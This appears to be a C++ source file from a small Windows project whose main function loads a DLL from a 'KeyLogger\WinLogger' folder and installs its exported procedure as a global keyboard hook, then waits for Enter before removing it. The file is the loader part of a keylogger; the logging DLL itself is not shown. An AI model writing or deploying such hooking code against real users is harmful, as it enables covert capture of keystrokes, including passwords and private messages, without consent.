// WindowPoject.cpp : Defines the entry point for the application.
//

#include "framework.h"
#include "WindowPoject.h"
#include <iostream>
#include <windows.h>
#include <string>
#include <cstdlib>
typedef void (*MyFuncType)();
HMODULE hModule;
HHOOK hHook;
#define MAX_LOADSTRING 100

void cleanup() {
	//unhook and free dll
    if (hHook) {
        UnhookWindowsHookEx(hHook);
    }
	// Free the DLL module
    if (hModule) {
        FreeLibrary(hModule);
    }
}


int APIENTRY wWinMain(_In_ HINSTANCE hInstance,
                     _In_opt_ HINSTANCE hPrevInstance,
                     _In_ LPWSTR    lpCmdLine,
                     _In_ int       nCmdShow)
{
    UNREFERENCED_PARAMETER(hPrevInstance);
    UNREFERENCED_PARAMETER(lpCmdLine);

    // TODO: Place code here.


    // Perform application initialization:

    HACCEL hAccelTable = LoadAccelerators(hInstance, MAKEINTRESOURCE(IDC_WINDOWPOJECT));

    // DebugDll.cpp : This file contains the 'main' function. Program execution begins and ends there.


	//clean up function at exit
	atexit(cleanup);

    hModule = LoadLibraryA("C:\\Users\\YuvalHitter\\Desktop\\KeyLogger\\WinLogger\\x64\\Debug\\WinLogger.dll");
    if (!hModule) {
        std::cout << "Failed to load DLL\n";
        return 1;
    }
    HOOKPROC keyBoardProc = (HOOKPROC)GetProcAddress(hModule, "MyWndProc");
    if (!keyBoardProc) {
        std::cout << "Failed to get function address\n";
        FreeLibrary(hModule);
        return 1;
    }
    hHook = SetWindowsHookEx(WH_KEYBOARD, keyBoardProc, hModule, 0);
    if (!hHook) {
        std::cout << "Failed to set hook\n";
        FreeLibrary(hModule);
        return 1;
    }
    //MSG msg;
    //while (GetMessage(&msg, NULL, 0, 0)) {
    //    TranslateMessage(&msg);
    //    DispatchMessage(&msg);
    //}
	//recive input from use to continue
    std::string UserInput;
	std::cout << "Press Enter to unhook and exit...\n";
    std::getline(std::cin, UserInput);
	cleanup();
    return 0;
}




